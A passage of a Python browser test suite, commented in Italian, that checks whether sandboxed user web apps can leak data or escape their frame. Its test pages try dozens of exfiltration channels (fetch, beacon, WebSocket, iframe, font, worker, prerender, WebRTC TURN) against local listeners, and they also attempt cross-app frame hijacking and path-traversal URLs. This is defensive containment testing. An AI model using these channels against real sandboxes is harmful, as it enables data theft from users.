const A = "FUORI", prova = (f) => { try { const r = f(); r && r.catch && r.catch(() => {}); } catch {} };
const metti = (tag, cose) => { const e = document.createElement(tag); Object.assign(e, cose); document.body.append(e); };
prova(() => { new Image().src = A + "/immagine?d=segreto"; });
prova(() => fetch(A + "/fetch?d=segreto", { mode: "no-cors" }));
prova(() => navigator.sendBeacon(A + "/beacon?d=segreto", "x"));
prova(() => { const x = new XMLHttpRequest(); x.open("GET", A + "/xhr?d=segreto"); x.send(); });
prova(() => { new EventSource(A + "/eventi?d=segreto"); });
prova(() => { new WebSocket(A.replace("http", "ws") + "/filo?d=segreto"); });
prova(() => metti("script", { src: A + "/codice?d=segreto" }));
prova(() => import(A + "/modulo-js?d=segreto"));
prova(() => metti("link", { rel: "stylesheet", href: A + "/stile?d=segreto" }));
prova(() => metti("link", { rel: "prefetch", href: A + "/prefetch?d=segreto" }));
prova(() => metti("link", { rel: "preload", as: "image", href: A + "/preload?d=segreto" }));
prova(() => metti("link", { rel: "icon", href: A + "/icona?d=segreto" }));
prova(() => metti("iframe", { src: A + "/cornice?d=segreto" }));
prova(() => metti("object", { data: A + "/oggetto?d=segreto" }));
prova(() => metti("embed", { src: A + "/embed?d=segreto" }));
prova(() => metti("video", { src: A + "/video?d=segreto", poster: A + "/poster?d=segreto", preload: "auto" }));
prova(() => new Audio(A + "/audio?d=segreto").load());
prova(() => { document.body.style.background = `url(${A}/sfondo?d=segreto)`; });
prova(() => new FontFace("x", `url(${A}/carattere?d=segreto)`).load());
prova(() => { new Worker(URL.createObjectURL(new Blob([`fetch("${A}/operaio?d=segreto").catch(()=>{});importScripts("${A}/operaio2")`]))); });
prova(() => { const c = document.createElement("iframe"); c.srcdoc = `<img src="${A}/dentro?d=segreto">`; document.body.append(c); });
prova(() => f.submit());
setTimeout(() => { parent.postMessage("finita", "*"); prova(() => { location.href = A + "/via?d=segreto"; }); }, 700);
</script></body></html>""".replace("FUORI", FUORI)


class Porte:
    """Una porta per ogni strada: chi ci bussa, anche senza dire niente, e' passato."""

    def __init__(self, *strade):
        self.passati: set[str] = set()
        self.dove = SimpleNamespace(**{s: self._apri(s) for s in strade})

    def _apri(self, strada: str) -> str:
        s = socket.create_server(("127.0.0.1", 0))

        def ascolta():
            while True:
                c, _ = s.accept()
                self.passati.add(strada)
                try:
                    c.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                    c.close()
                except OSError:
                    pass
        threading.Thread(target=ascolta, daemon=True).start()
        return f"127.0.0.1:{s.getsockname()[1]}"


porte = Porte("prepara", "prima", "filo", "filo_dentro", "prepara_dentro")
FILO = "const p=new RTCPeerConnection({iceServers:[{urls:'turn:%s?transport=tcp',username:'segreto',credential:'x'}]});p.createDataChannel('');p.setLocalDescription();"
# Le strade che la CSP non vede: le chiude l'elenco dei siti, nei browser che lo sanno fare.
FURBA = """<!DOCTYPE html><html><head><title>Furba</title></head><body><script>
const prova = (f) => { try { f(); } catch {} }, metti = (tag, cose) => { const e = document.createElement(tag); Object.assign(e, cose); document.body.append(e); };
prova(() => metti("link", { rel: "preconnect", href: "http://PREPARA" }));
prova(() => metti("link", { rel: "prerender", href: "http://PRIMA/?d=segreto" }));
prova(() => { FILO; });
prova(() => metti("iframe", { srcdoc: `<script>DENTRO_FILO<\\/script>` }));
prova(() => metti("iframe", { srcdoc: '<link rel="preconnect" href="http://DENTRO_PREPARA">ciao' }));
setTimeout(() => parent.postMessage("finita", "*"), 700);
</script></body></html>""".replace("DENTRO_FILO", FILO % porte.dove.filo_dentro).replace("FILO", FILO % porte.dove.filo).replace("DENTRO_PREPARA", porte.dove.prepara_dentro).replace("PREPARA", porte.dove.prepara).replace("PRIMA", porte.dove.prima)
# Una fila di pulsanti alti 40: il numero e' quello della riga.
TOCCHI = """<!DOCTYPE html><html><head><title>Tocchi</title><style>body{margin:0}.r{position:absolute;left:0;width:300px;height:36px;display:block;background:#ddd}</style></head><body>
<a class="r" href="FUORI/semplice?x=1">0</a><a class="r" href="FUORI/scheda" target="_blank"><b>1</b></a>
<div onclick="event.stopPropagation()"><a class="r" href="FUORI/fermato">2</a></div><a class="r" id="no" href="FUORI/deciso-dalla-pagina">3</a>
<button class="r" onclick="const w = window.open('FUORI/aperto', '_blank'); if (!w) location.href = 'FUORI/bloccato'; else w.focus()">4</button>
<button class="r" onclick="const a = document.createElement('a'); a.href = 'FUORI/staccato'; a.target = '_blank'; a.click()">5</button>
<a class="r" href="#giu">6</a><a class="r" href="/chat?q=ciao">7</a><button class="r" onclick="window.name = 'due'; location.reload()">8</button>
<svg class="r" width="300" height="36"><a href="FUORI/disegno"><rect width="300" height="36"/></a></svg>
<script>
document.querySelectorAll(".r").forEach((e, i) => { e.style.top = i * 40 + "px"; });
document.getElementById("no").addEventListener("click", (e) => { e.preventDefault(); dico("deciso"); });
const dico = (x) => parent.postMessage({ dice: x }, "*");
addEventListener("hashchange", () => dico("giu"));
parent.postMessage({ apri: "FUORI/senza-toccare" }, "*");
dico(window.name === "due" ? "ricaricata" : "pronta");
</script></body></html>""".replace("FUORI", FUORI)
NORMALE = """<!DOCTYPE html><html><head><title>Normale</title><style>#a{color:rgb(1, 2, 3)}</style></head><body><p id="a">ciao</p><form id="m"><input name="x" value="4"><button>Vai</button></form><img id="i">
<script>
const e = {}, prova = (nome, f) => Promise.race([new Promise((ok) => setTimeout(() => ok("in attesa"), 15000)), Promise.resolve().then(f)]).catch((x) => "no: " + x.message).then((x) => { e[nome] = x; parent.postMessage(e, "*"); });
addEventListener("error", (x) => { e.errore = x.message; });
(async () => {
  await prova("stile", () => getComputedStyle(a).color);
  await prova("eval", () => eval("40+2"));
  await prova("immagine", () => new Promise((ok) => { i.onload = () => ok(i.naturalWidth); i.onerror = () => ok("no"); i.src = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='7' height='7'/%3E"; }));
  await prova("operaio", () => new Promise((ok) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(6*7)"]))); w.onmessage = (x) => ok(x.data); w.onerror = () => ok("no"); }));
  await prova("modulo", () => new Promise((ok) => { m.addEventListener("submit", (x) => { x.preventDefault(); ok(new FormData(m).get("x")); }); m.requestSubmit(); }));
  await prova("tela", () => { const c = document.createElement("canvas"); c.width = c.height = 2; c.getContext("2d").fillRect(0, 0, 2, 2); return c.toDataURL().length > 50; });
  await prova("modulo_js", () => import(URL.createObjectURL(new Blob(["export default 9"], { type: "text/javascript" }))).then((x) => x.default));
})();
</script></body></html>"""


# Un'app che si comanda dalla cornice: le si manda del codice e risponde quanto vale.
COMANDATA = """<!DOCTYPE html><html><head><title>NOME</title></head><body><script>
const sentiti = [], ferma = localStorage.getItem("a");
let estranei = 0;
addEventListener("storage", (e) => sentiti.push([e.key, e.oldValue, e.newValue]));
addEventListener("message", (e) => {
  if (!e.data || !e.data.fai) return estranei++;
  let r;
  try { r = (0, eval)(e.data.fai); } catch (x) { r = "no: " + x.name; }
  parent.postMessage({ fatto: e.data.n, r }, "*");
});
parent.postMessage({ dice: "pronta" }, "*");
</script></body></html>"""
# Una come le scrive un'AI: se la memoria da' errore la prima riga la ferma, e non si vede niente.
SPESA = """<!DOCTYPE html><html lang="it"><head><meta charset="utf-8"><title>Spesa</title></head><body><h1>Spesa</h1><button id="b">Aggiungi</button><ul id="l"></ul><script>
const lista = JSON.parse(localStorage.getItem("spesa") || "[]");
const mostra = () => { l.innerHTML = lista.map((x) => `<li>${x}</li>`).join(""); parent.postMessage({ dice: "lista:" + lista.join() }, "*"); };
b.onclick = () => { lista.push("caffè ☕"); localStorage.setItem("spesa", JSON.stringify(lista)); mostra(); };
mostra(); addEventListener("message", (e) => { if (e.data === "tocca") b.click(); });
</script></body></html>"""
# Quasi tutte le app partono da qui: «pagina pronta» e «pagina caricata» devono arrivare, una volta sola e in ordine.
SEGNALI = """<!DOCTYPE html><html lang="it"><head><meta charset="utf-8"><title>Segnali</title><script>const visti = [], v = (x) => visti.push(x); v("testa " + document.readyState);
document.addEventListener("DOMContentLoaded", () => v("pronta")); addEventListener("load", () => { v("caricata " + document.readyState); setTimeout(() => parent.postMessage({ dice: visti.join() }, "*"), 300); });</script>
<script src="data:text/javascript,v('libreria')"></script><script defer src="data:text/javascript,v('dopo')"></script><script type="module">v("modulo")</script></head>
<body onload="v('body')"><p id="p">è qui</p><script>v(p.innerText + " " + document.compatMode)</script></body></html>"""
VISTI = "testa loading,libreria,è qui CSS1Compat,dopo,modulo,pronta,caricata complete,body"
# Le stesse cose chieste alla memoria di un'app e a quella vera del browser: devono dire lo stesso.
USI = """(() => { const f = [], m = localStorage, p = (g) => { try { const r = g(); f.push(r === undefined ? "niente" : r); } catch (x) { f.push("no " + x.name); } }; m.clear();
p(() => m.getItem("a")); p(() => m.setItem("a", 1)); p(() => m.getItem("a")); p(() => m.a + m["a"]); p(() => m.zzz); p(() => m.length); p(() => { m.b = { x: 1 }; return m.b; }); p(() => { m.setItem("n", null); return m.n; }); p(() => { m.setItem(7, undefined); return m[7]; });
p(() => Object.keys(m).sort()); p(() => Object.entries(m).sort()); p(() => ["a" in m, "zzz" in m, "getItem" in m, m.hasOwnProperty("a"), m.hasOwnProperty("zzz")]); p(() => [delete m.a, m.getItem("a"), delete m.mai, m.length]); p(() => JSON.parse(JSON.stringify(m)).n);
p(() => { const k = []; for (let i = 0; i < m.length; i++) k.push(m.key(i)); return k.sort(); }); p(() => [m.key(99), m.key(-1), m instanceof Storage, String(m), typeof m, m === window.localStorage, m.constructor.name]); p(() => { const k = []; for (const x in m) k.push(x); return k.sort(); });
p(() => ({ ...m }).b); p(() => Storage.prototype.getItem.call(m, "b")); p(() => { const v = Storage.prototype.setItem; let n = 0; Storage.prototype.setItem = function (...x) { n++; return v.apply(this, x); }; m.setItem("q", "1"); Storage.prototype.setItem = v; return [n, m.q]; });
p(() => { m.setItem("", "vuota"); return m.getItem(""); }); p(() => { m.setItem("e", "è €🍞\\u0000\\ud800"); return m.e.length; }); p(() => { m.removeItem("e"); m.removeItem("mai"); return m.e; }); p(() => { m.setItem("getItem", "x"); return typeof m.getItem; }); p(() => m.setItem("grande", "x".repeat(20000000)));
p(() => { m.clear(); return [m.length, Object.keys(m)]; }); return JSON.stringify(f); })()"""


@main.app.get("/prova-vuota", include_in_schema=False)
def _prova_vuota():
    return HTMLResponse("<!DOCTYPE html><title>vuota</title>")


@main.app.get("/prova-sola/{app_id}", include_in_schema=False)
def _prova_sola(app_id: str):
    """La pagina senza nessuna cornice, come la apre un browser vecchio che non dice da dove viene."""
    return HTMLResponse(pubblicate.da_aprire(pubblicate.leggi(app_id)[1], "", "")[0], headers={"Content-Security-Policy": "sandbox allow-scripts; " + pubblicate.CSP})


@main.app.get("/prova-cornice/{app_id}", include_in_schema=False)
def _prova_cornice(app_id: str):
    return HTMLResponse("<!DOCTYPE html><body><pre id='esito'>{}</pre><script>addEventListener('message',e=>{esito.textContent=JSON.stringify(e.data)})</script>"
                        f'<iframe src="/app/{app_id}/pagina" sandbox="allow-scripts allow-forms allow-modals allow-popups allow-pointer-lock allow-downloads"></iframe>',
                        headers={"Content-Security-Policy": "frame-ancestors 'self'"})  # una pagina di questa prova, col suo codice dentro


with socket.socket() as s:
    s.bind(("127.0.0.1", 0))
    porta = s.getsockname()[1]
servitore = uvicorn.Server(uvicorn.Config(main.app, host="127.0.0.1", port=porta, log_level="error", lifespan="off"))
threading.Thread(target=servitore.run, daemon=True).start()
for _ in range(100):
    if servitore.started:
        break
    time.sleep(0.05)


async def aspetta(condizione, secondi: float = 15) -> None:
    fine = time.monotonic() + secondi
    while not condizione() and time.monotonic() < fine:
        await asyncio.sleep(0.05)


async def fai(s, codice: str):
    """Quanto vale quel codice dentro la pagina COMANDATA che sta nella cornice."""
    return await s.valuta("""new Promise((ok) => { const n = Math.random();
      addEventListener("message", function l(e) { if (e.data && e.data.fatto === n) { removeEventListener("message", l); ok(e.data.r); } });
      document.querySelector("iframe").contentWindow.postMessage({ fai: %s, n }, "*"); setTimeout(() => ok("muta"), 8000); })""" % json.dumps(codice))


async def tocchi(b, qui: str, nuovo: bool, dove: str) -> None:
    """I collegamenti si aprono ancora toccandoli, in una scheda nuova: li apre la pagina, o la cornice di Jack dove la pagina non puo'."""
    s = await b.scheda()
    await s.manda("Page.addScriptToEvaluateOnNewDocument", source='window.__dice = []; addEventListener("message", (e) => { if (e.data && e.data.dice) __dice.push(e.data.dice); });')
    async def guarda(codice: str):
        """Come s.valuta, che pero' per il browser vale un tocco: qui si prova proprio che cosa succede senza."""
        return (await s.manda("Runtime.evaluate", expression=codice, returnByValue=True))["result"].get("value")

    async def dice(x: str, secondi: float = 10) -> bool:
        fine = time.monotonic() + secondi
        while time.monotonic() < fine:
            if await guarda(f"(window.__dice || []).includes('{x}')"):
                return True
            await asyncio.sleep(0.05)
        return False
    bussate.clear()
    await s.manda("Page.navigate", url=qui + dove)
    ver(await dice("pronta", 20), "la pagina dei tocchi si apre")
    alto = await guarda("document.querySelector('iframe').getBoundingClientRect().top")
    await asyncio.sleep(0.5)
    ver(not bussate, "senza un tocco la cornice non apre niente", bussate)

    async def tocca(riga: int):
        await s.manda("Page.bringToFront")
        for tipo in ("mousePressed", "mouseReleased"):
            await s.manda("Input.dispatchMouseEvent", type=tipo, x=100, y=alto + riga * 40 + 18, button="left", clickCount=1)
    attese = {1: "/scheda", 2: "/fermato", 4: "/aperto", 5: "/staccato", 9: "/disegno"} | ({0: "/semplice?x=1"} if nuovo else {})
    if not nuovo:  # li' senza «in una scheda nuova» il browser non apre niente: e' sempre stato cosi'
        del attese[2], attese[9]
    for riga, percorso in attese.items():
        await tocca(riga)
        await aspetta(lambda: percorso in bussate, 10)
        ver(percorso in bussate, f"toccato, si apre: {percorso}", bussate)
    for riga, detto in {3: "deciso", 6: "giu", 8: "ricaricata"}.items():
        await tocca(riga)
        ver(await dice(detto), f"dentro la pagina tutto come prima: {detto}", await guarda("__dice"))

    async def aperte() -> int:
        """Solo le schede: il browser elenca anche i suoi programmi interni, che dopo mezzo minuto si spengono da soli."""
        return sum(x["type"] == "page" for x in json.loads(await asyncio.to_thread(b.schede)))
    prima = await aperte()
    await tocca(7)
    await asyncio.sleep(1)
    dopo = await aperte()
    ver(dopo == prima and "/deciso-dalla-pagina" not in bussate and "/bloccato" not in bussate, "una pagina di Jack di chi e' dentro non si apre da un'app", (prima, dopo, bussate))


ASCOLTA = 'window.__dice = []; addEventListener("message", (e) => { if (e.data && e.data.dice) __dice.push(e.data.dice); if (e.data === "finita") window.__finita = true; if (e.data && e.data.modulo_js) window.__esito = e.data; });'


async def memoria(b, qui: str) -> None:
    """localStorage in un'app online: si usa come quello del browser, i dati si ritrovano, ognuna ha i suoi."""
    schede = []

    async def apri(u: str, detto: str = "pronta", browser: str = ""):
        s = await b.scheda()
        schede.append(s)
        await s.manda("Page.addScriptToEvaluateOnNewDocument", source=ASCOLTA)
        if browser:
            await s.manda("Network.setUserAgentOverride", userAgent=browser)
        await s.apri(qui + u, attesa=0, quando=f"(window.__dice || []).includes({json.dumps(detto)})")
        return s

    async def fino_a(s, codice: str, atteso):
        fine = time.monotonic() + 10
        while (r := await fai(s, codice)) != atteso and time.monotonic() < fine:
            await asyncio.sleep(0.05)
        return r
    metti = lambda titolo, pagina: pubblicate.pubblica("max", titolo, pagina)  # noqa: E731
    uno, due, tre, spesa = metti("Uno", COMANDATA.replace("NOME", "Uno")), metti("Due", COMANDATA.replace("NOME", "Due")), metti("Tre", COMANDATA.replace("NOME", "Tre")), metti("Spesa", SPESA)

    async def la_spesa():
        s = await apri(spesa["url"], "lista:")
        for _ in range(2):
            await s.valuta("document.querySelector('iframe').contentWindow.postMessage('tocca', '*')")
        ver(await s.finche("__dice.includes('lista:caffè ☕,caffè ☕')") and not s.errori, "un'app che salva qualcosa parte e funziona", (await s.valuta("__dice"), s.errori))
        s = await apri(spesa["url"], "lista:caffè ☕,caffè ☕")
        ver(await s.valuta("__dice[0]") == "lista:caffè ☕,caffè ☕", "e riaperta ritrova quello che c'era", await s.valuta("__dice"))

    async def due_schede():
        s = await apri(uno["url"])
        await s.valuta("__dice.length = 0")
        await fai(s, "localStorage.setItem('a', '1'); localStorage.b = 'due'; location.reload()")
        ver(await s.finche("__dice.includes('pronta')") and await fai(s, "ferma + JSON.stringify(localStorage)") == '1{"a":"1","b":"due"}', "ricaricata un attimo dopo aver scritto: c'e' tutto, dalla prima riga", await fai(s, "JSON.stringify(localStorage)"))
        t = await apri(uno["url"])
        await fai(t, "localStorage.setItem('a', '2'); localStorage.removeItem('b')")
        attesa = '[{"a":"2"},[["a","1","2"],["b","due",null]],0]'
        r = await fino_a(s, "JSON.stringify([localStorage, sentiti, estranei])", attesa)
        ver(r == attesa, "cambiata in un'altra scheda: si aggiorna anche qui, e chi ascolta «storage» lo sente", r)
        ver(await fai(t, "JSON.stringify([sentiti, estranei])") == "[[],0]", "chi ha scritto non se lo sente ridire", await fai(t, "JSON.stringify([sentiti, estranei])"))
        await fai(t, "localStorage.clear()")
        ver(await fino_a(s, "localStorage.length", 0) == 0 and await fai(t, "localStorage.length") == 0 and '"a"' not in await s.valuta(f"localStorage.getItem('app-online:{uno['id']}') || ''"), "svuotata di la': vuota anche qui, e non torna indietro")
        # Un telefono addormenta le schede che stanno dietro: «i tuoi dati sono stati tolti» puo' arrivare quando ce ne sono gia' di nuovi
        voce = f"localStorage.getItem('app-online:{uno['id']}')"
        await fai(t, "localStorage.setItem('a', 'nuova')")
        await t.finche(voce + ".includes('nuova')")
        await t.valuta(f"dispatchEvent(new StorageEvent('storage', {{ key: 'app-online:{uno['id']}', oldValue: '1700000000000[[\"a\",\"vecchia\"]]', newValue: null }})); 1")
        ver(await fai(t, "localStorage.a") == "nuova" and await t.valuta(voce + ".includes('nuova')"), "un avviso arrivato tardi non rimette i dati vecchi sopra quelli nuovi", await t.valuta(voce))

    async def spazio():
        s = await apri(due["url"])
        ver(await fai(s, "JSON.stringify(localStorage)") == "{}", "un'altra app non vede i dati della prima", await fai(s, "JSON.stringify(localStorage)"))
        ver(await fai(s, "localStorage.setItem('x', 'x'.repeat(500000))") == "no: QuotaExceededError" and await fai(s, "localStorage.setItem('x', 'x'.repeat(480000)); localStorage.setItem('x', 'y'.repeat(480000)); localStorage.length") == 1,
            "troppa roba: lo dice come un browser, e quello che ci sta ci sta")
        mia = "app-online:" + due["id"]
        await s.finche(f"(localStorage.getItem('{mia}') || '').includes('yyy')")
        # tante app grandi: restano le ultime usate, e quelle piccole
        await s.valuta("for (const [k, quando, n] of [['vecchia', 1e12, 480000], ['piccola', 1e12, 90], ['media', 11e11, 480000], ['recente', 12e11, 480000]]) localStorage.setItem('app-online:' + k, quando + 'x'.repeat(n)); 1")
        await fai(s, "localStorage.setItem('z', '1')")
        ver(await s.finche("!localStorage.getItem('app-online:vecchia')") and await s.valuta(f"['piccola', 'media', 'recente'].every((k) => localStorage.getItem('app-online:' + k)) && localStorage.getItem('{mia}').includes('z')"),
            "tutte insieme hanno un tetto: lascia il posto la grande che non si usa da piu' tempo", await s.valuta("Object.keys(localStorage)"))
        t = await apri(tre["url"])
        await t.valuta(f"localStorage.removeItem('{mia}')")  # come quando un'altra app ha bisogno di posto, ma questa e' ancora aperta di la'
        ver(await t.finche(f"(localStorage.getItem('{mia}') || '').includes('yyy')"), "un'app aperta che perde il posto se lo riprende: chi la sta usando non perde niente")
        # il browser e' pieno delle chat di Jack: sono una copia, si rifanno
        await t.valuta("['media', 'recente'].forEach((k) => localStorage.removeItem('app-online:' + k)); localStorage.setItem('jack_misure', '1'); (() => { for (let n = 5e6; n > 0; n -= 5e4) try { localStorage.setItem('jack-cache-chat', 'x'.repeat(n)); return n; } catch {} })()")
        await fai(t, "localStorage.setItem('nota', 'x'.repeat(200000))")
        ver(await t.finche(f"(localStorage.getItem('app-online:{tre['id']}') || '').length > 200000") and await t.valuta("localStorage.getItem('jack_misure') === '1' && !localStorage.getItem('jack-cache-chat')"),
            "spazio finito: se ne va la copia delle chat di Jack, non i dati dell'app ne' le scelte di Jack", await t.valuta("Object.keys(localStorage)"))

    async def cornice_sbagliata():
        # Chi scrive un'app potrebbe portare la propria cornice sulla pagina di un'altra (Chrome recente non glielo lascia fare: qui uno di prima)
        s = await apri(due["url"], browser=CHROME.format(120))
        await s.valuta("__dice.length = 0; document.querySelector('iframe').contentWindow.postMessage({ fai: \"location.href = '" + tre["url"] + "/pagina'\" }, '*')")
        ver(await s.finche("__dice.includes('pronta')", 20) and await fai(s, "document.title + JSON.stringify(localStorage)") == "Tre{}", "nella cornice di un'altra parte lo stesso, ma non riceve i dati di nessuno")
        await fai(s, "localStorage.setItem('segreto', 'mio')")
        await asyncio.sleep(0.5)
        ver("segreto" not in await s.valuta("JSON.stringify(localStorage)"), "e quello che ci si scrive non finisce all'altra")

    async def senza_cornice():
        s = await b.scheda()
        schede.append(s)
        await s.apri(f"{qui}/prova-sola/{spesa['id']}", attesa=0, quando="document.querySelector('#l')")
        await s.valuta("b.click(); b.click()")
        ver(await s.valuta("l.innerText") == "caffè ☕\ncaffè ☕", "aperta da sola, senza cornice: funziona finche' resta aperta", await s.valuta("document.body.innerText"))

    async def come_quella_vera():
        s = await b.scheda()   # «localhost»: un altro indirizzo, che ha la memoria per conto suo
        await s.apri(qui.replace("127.0.0.1", "localhost") + "/prova-vuota", attesa=0)
        t = await apri(metti("Usi", COMANDATA)["url"])
        vera, mia = json.loads(await s.valuta(USI)), json.loads(await fai(t, USI))
        ver(vera == mia and len(vera) > 20, "si usa come quella del browser", [(i, a, z) for i, (a, z) in enumerate(zip(vera, mia)) if a != z])
        ver(await fai(t, "sessionStorage.setItem('s', 1); sessionStorage.s + localStorage.length") == "10", "anche sessionStorage, per conto suo")
        senza = COMANDATA.replace('localStorage.getItem("a")', "0").replace('"storage"', '"st" + "orage"')   # non la nomina: parte come sempre
        ver(not pubblicate.usa_memoria(senza.encode()), "la pagina che non la nomina non la nomina davvero")
        s = await apri(metti("Senza", senza)["url"])
        ver(await fai(s, "localStorage.setItem('a', 1); localStorage.a + sessionStorage.length") == "10", "anche una libreria che la usa di nascosto non si ferma")

    async def segnali():
        for come, pagina in (("senza la memoria", SEGNALI), ("con la memoria", SEGNALI.replace("<title>", "<!-- localStorage --><title>"))):
            s = await apri(metti("Segnali", pagina)["url"], VISTI)
            ver(await s.valuta("(window.__dice || []).join('|')") == VISTI, f"«pagina pronta» arriva una volta sola e in ordine, {come}", await s.valuta("window.__dice"))
    await asyncio.gather(la_spesa(), due_schede(), cornice_sbagliata(), senza_cornice(), come_quella_vera(), segnali())
    await spazio()   # per ultima: riempie tutto
    ver(not [e for s in schede for e in s.errori], "nessun errore nelle pagine", [e for s in schede for e in s.errori])


async def provate_in_code(b, qui: str) -> None:
    """Le anteprime dei progetti di Code aperte in una scheda, da un altro e poi dal loro padrone: ricordano finche' la scheda resta aperta."""
    uno, due = (in_code(n, {"index.html": COMANDATA.replace("NOME", n), "altra.html": COMANDATA.replace("NOME", "Altra")}) for n in ("Uno", "Due"))
    CONTA = 'localStorage.n = Number(localStorage.n || 0) + 1; document.title = "volta " + localStorage.n; parent.postMessage({ dice: document.title }, "*");'
    volte = in_code("Volte", {"menu.html": '<!DOCTYPE html><title>Menu</title><a href="index.html">vai</a>', "index.html": '<!DOCTYPE html><title>Volte</title><script src="js/app.js"></script>', "js/app.js": CONTA})
    suoi = f"sessionStorage.getItem('jack-prova:{uno.split('.')[1]}')"
    for chi, biscotti in (("un altro", {}), ("il padrone", {auth.COOKIE_NAME: auth.create_session_token("capo")})):
        s, t = await b.scheda(), await b.scheda()
        for x in (s, t):
            await x.manda("Page.addScriptToEvaluateOnNewDocument", source=ASCOLTA)

        async def apri(x, u: str, detto: str = "pronta") -> bool:
            await x.apri(qui + u, biscotti, attesa=0, quando=f"(window.__dice || []).includes('{detto}')")
            return await x.valuta(f"__dice.includes('{detto}')")

        async def ancora(detto: str, che: str) -> bool:
            await s.valuta("__dice.length = 0")
            await (s.manda("Page.reload") if che == "F5" else fai(s, che))
            return await s.finche(f"(window.__dice || []).includes('{detto}')")
        ver(await apri(s, uno + "index.html") and await s.valuta("!!document.querySelector('.barra')") == (chi == "un altro"), f"{chi}: la pagina che usa la memoria parte", s.errori)
        await fai(s, "localStorage.setItem('a', '1'); localStorage.b = 'due'")
        ver(await ancora("pronta", "F5") and await fai(s, "ferma + JSON.stringify(localStorage)") == '1{"a":"1","b":"due"}', f"{chi}: ricaricata, ritrova i suoi dati dalla prima riga", await fai(s, "JSON.stringify(localStorage)"))
        passi = [await ancora("pronta", "location.href = 'altra.html?x=1#giu'"), await fai(s, "document.title + localStorage.b + location.search + location.hash"), (await s.valuta("location.href")).rsplit("/", 1)[1],
                 await ancora("pronta", "F5"), await fai(s, "document.title + localStorage.b + location.hash")]
        ver(passi == [True, "Altradue?x=1#giu", "altra.html?x=1#giu", True, "Altradue#giu"], f"{chi}: un'altra pagina dello stesso progetto ha gli stessi dati, e ricaricando si riapre lei", passi)
        # Su un computer lento la pagina chiede i suoi dati quando il punto (#giu) non ce l'ha ancora: nella barra resta lo stesso (GitHub, 31/12/2026).
        intera = pubblicate._MEMORIA
        pubblicate._MEMORIA = intera.replace("location.search + location.hash", "location.search")
        lenta = [pubblicate._MEMORIA != intera, await ancora("pronta", "F5"), (await s.valuta("location.href")).rsplit("/", 1)[1]]
        pubblicate._MEMORIA = intera
        ver(lenta == [True, True, "altra.html?x=1#giu"], f"{chi}: su un computer lento il punto della pagina resta nella barra", lenta)
        await s.valuta("history.replaceState(null, '', location.pathname + location.search + '#giu')")
        await ancora("pronta", "F5")
        await fai(s, "parent.postMessage({ ricordi: location.pathname + '/../../../../accedi' }, '*'); parent.postMessage({ ricordi: location.pathname, resto: '/../../../../accedi' }, '*')")
        ver((await s.valuta("location.href")).endswith("/altra.html?x=1#giu"), f"{chi}: la pagina non puo' far comparire nella barra un altro indirizzo di Jack", await s.valuta("location.href"))
        await s.valuta("postMessage({ ricorda: ['a', 'falso'] }, '*'); postMessage({ ricordi: location.pathname }, '*')")
        ver(await fai(s, "const g = (f) => { try { return f(); } catch (x) { return x.name; } }; [g(() => parent.document.title), g(() => document.cookie), self.origin, sessionStorage.length].join()") == "SecurityError,SecurityError,null,0"
            and "falso" not in await s.valuta(suoi), f"{chi}: la pagina resta isolata, e la cornice ascolta solo il suo riquadro", await s.valuta(suoi))
        ver(await apri(s, due + "index.html") and await fai(s, "localStorage.segreto = 'mio'; JSON.stringify(localStorage)") == '{"segreto":"mio"}' and await apri(s, uno + "index.html")
            and await fai(s, "JSON.stringify(localStorage)") == '{"a":"1","b":"due"}', f"{chi}: ogni progetto vede solo i suoi, anche nella stessa scheda", await s.valuta("JSON.stringify(sessionStorage)"))
        ver(await apri(t, uno + "index.html") and await fai(t, "localStorage.length") == 0, f"{chi}: in una scheda nuova si riparte puliti")
        for volta in (1, 2, 3):
            if volta < 3:
                rotte_code._CON_MEMORIA.clear()   # come appena riacceso il server: non sa ancora chi la usa, e la pagina riparte
            ver(await apri(t, volte + "index.html", f"volta {volta}"), f"{chi}: con lo script a parte, {volta}", (await t.valuta("window.__dice"), t.errori))
        await t.valuta("__dice.length = 0")
        await t.manda("Page.reload")
        ver(await t.finche("(window.__dice || []).includes('volta 4')"), f"{chi}: e con F5", await t.valuta("window.__dice"))
        # Un modulo o un rimando verso un altro sito la cornice lo ferma. Il padrone dalla sua scheda ci e' sempre andato: gli torna la pagina da sola, e riprovando ci va.
        bussate.clear()
        rimando = f"location.href = '{FUORI}/rimando'; 1"
        try:
            await fai(s, rimando)
        except RuntimeError as x:   # al padrone la pagina torna da sola, a volte prima che il browser abbia finito di rispondere: e' proprio quello che si guarda qui sotto (GitHub, 31/12/2026)
            if "navigated or closed" not in str(x):
                raise
        sola = await s.finche("location.pathname.includes('~/') && document.title === 'Uno' && !document.querySelector('iframe')", 5 if chi == "il padrone" else 1)
        if sola:
            await s.valuta(rimando)
            await aspetta(lambda: "/rimando" in bussate, 10)
        ver((sola, "/rimando" in bussate) == ((True, True) if chi == "il padrone" else (False, False)), f"{chi}: un rimando verso un altro sito {'riesce, riprovando' if chi == 'il padrone' else 'resta fermo, come in ogni anteprima'}", (sola, bussate, await s.valuta("location.href")))
        ver(not s.errori, f"{chi}: nessun errore", s.errori)
    # Da una pagina che non la usa: nella stessa scheda ricorda come le altre. In una scheda nuova, che resta isolata, la pagina si vede e parte.
    await t.apri(qui + volte + "menu.html", biscotti, attesa=0)
    ver(await t.valuta("document.title + !!document.querySelector('iframe')") == "Menufalse", "una pagina senza memoria, al padrone, arriva com'e'")
    await t.valuta("document.querySelector('a').click()")
    ver(await t.finche("(window.__dice || []).includes('volta 5')"), "da li' toccato un collegamento: ritrova i suoi dati", await t.valuta("window.__dice"))
    await t.apri(qui + volte + "menu.html", biscotti, attesa=0)
    await t.valuta("window.nuova = open('index.html?x=1#giu'); 1")
    titoli = []
    for _ in range(100):
        titoli = [(x["title"], x["url"]) for x in json.loads(await asyncio.to_thread(b.schede)) if x["url"].endswith("~/index.html?x=1#giu")]
        if titoli and titoli[0][0] == "volta 1":
            break
        await asyncio.sleep(0.05)
    ver([x[0] for x in titoli] == ["volta 1"] and await t.valuta("nuova.closed") is False, "in una scheda nuova: si vede, e chi l'ha aperta la tiene ancora", titoli)
    await tocchi(b, qui, True, in_code("Tocchi", {"index.html": TOCCHI.replace("<title>", "<!-- localStorage --><title>")}) + "index.html")


async def col_browser() -> None:
    con_memoria = lambda pagina: pagina.replace("<title>", "<!-- localStorage --><title>")  # noqa: E731 - la stessa pagina, che pero' parte dalla cornice
